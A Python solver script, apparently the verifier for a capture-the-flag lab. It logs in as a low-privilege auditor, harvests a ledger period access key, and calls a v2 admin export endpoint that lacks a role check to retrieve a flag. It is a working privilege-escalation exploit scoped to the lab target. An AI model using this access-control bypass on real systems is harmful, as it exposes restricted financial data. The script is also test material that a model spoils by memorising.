"""Exploit the v2 ledger export that misses the admin-role check."""

from __future__ import annotations

import http.cookiejar
import json
import sys
import urllib.error
import urllib.request
from pathlib import Path

import yaml

CHALLENGE_DIR = Path(__file__).resolve().parents[1]
TARGET = yaml.safe_load((CHALLENGE_DIR / "challenge.yml").read_text(encoding="utf-8"))["lab"]["target"].rstrip("/")


def request_json(
    opener,
    path: str,
    *,
    method: str = "GET",
    payload: dict | None = None,
    headers: dict[str, str] | None = None,
) -> tuple[int, dict]:
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    request_headers = dict(headers or {})
    if data is not None:
        request_headers["Content-Type"] = "application/json"
    request = urllib.request.Request(f"{TARGET}{path}", data=data, headers=request_headers, method=method)
    try:
        with opener.open(request, timeout=8) as response:
            return response.status, json.loads(response.read().decode("utf-8"))
    except urllib.error.HTTPError as exc:
        body = exc.read().decode("utf-8", "replace")
        try:
            return exc.code, json.loads(body)
        except json.JSONDecodeError:
            return exc.code, {"raw": body}


def extract_flag() -> str:
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

    status, login = request_json(
        opener,
        "/api/login",
        method="POST",
        payload={"username": "auditor", "password": "audit-pass-2027"},
    )
    if status != 200 or login.get("user", {}).get("role") != "auditor":
        raise ValueError("Login auditor gagal.")

    status, v2_status = request_json(opener, "/api/v2/status")
    if status != 200 or v2_status.get("documentation") != "/api/v2/openapi.json":
        raise ValueError("API v2 status tidak menunjukkan dokumentasi OpenAPI.")

    status, openapi = request_json(opener, "/api/v2/openapi.json")
    export_spec = openapi.get("paths", {}).get("/api/v2/admin/ledger/export", {}).get("get", {})
    param_names = {item.get("name") for item in export_spec.get("parameters", [])}
    if status != 200 or not {"X-Ledger-Region", "X-Period-Key"} <= param_names:
        raise ValueError("OpenAPI v2 tidak memuat endpoint ekspor dan header yang diharapkan.")

    status, legacy = request_json(opener, "/api/v1/admin/ledger/export")
    if status != 403:
        raise ValueError(f"Endpoint v1 seharusnya menolak auditor dengan 403, tetapi HTTP {status}.")

    status, periods = request_json(opener, "/api/ledger/periods")
    current = periods.get("current") if status == 200 else None
    if not current:
        raise ValueError("Daftar periode ledger gagal dibaca.")

    status, detail = request_json(opener, f"/api/ledger/periods/{current}")
    access_key = detail.get("access_key") if status == 200 else None
    if not isinstance(access_key, str) or not access_key:
        raise ValueError("Access key periode tidak ditemukan.")

    status, export = request_json(
        opener,
        "/api/v2/admin/ledger/export",
        headers={"X-Ledger-Region": "north", "X-Period-Key": access_key},
    )
    flag = export.get("flag") if status == 200 else None
    if not isinstance(flag, str):
        raise ValueError(f"Ekspor v2 gagal: HTTP {status} {export}")
    return flag


def main() -> int:
    try:
        print(extract_flag())
    except Exception as exc:  # noqa: BLE001
        print(f"Verifier gagal: {exc}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
